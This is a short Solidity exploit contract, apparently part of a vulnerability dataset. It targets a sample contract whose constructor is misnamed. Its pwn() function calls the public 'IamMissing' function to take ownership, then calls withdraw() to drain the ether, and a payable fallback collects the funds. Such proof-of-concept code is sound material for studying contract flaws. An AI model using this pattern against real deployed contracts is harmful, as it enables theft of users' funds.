pragma solidity ^0.4.24;

import "../dataset/access_control/incorrect_constructor_name1.sol";

contract IncorrectConstructorAttack {
    Missing public target;

    constructor(address _target) public {
        target = Missing(_target);
    }

    // Exploit: since the real constructor was never set (wrong name),
    // the "IamMissing" function is callable by anyone and makes the
    // attacker the owner, enabling a full drain via withdraw().
    function pwn() public {
        target.IamMissing();
        target.withdraw();
    }

    // Receive the drained ether from the victim's withdraw().
    function () public payable {}
}
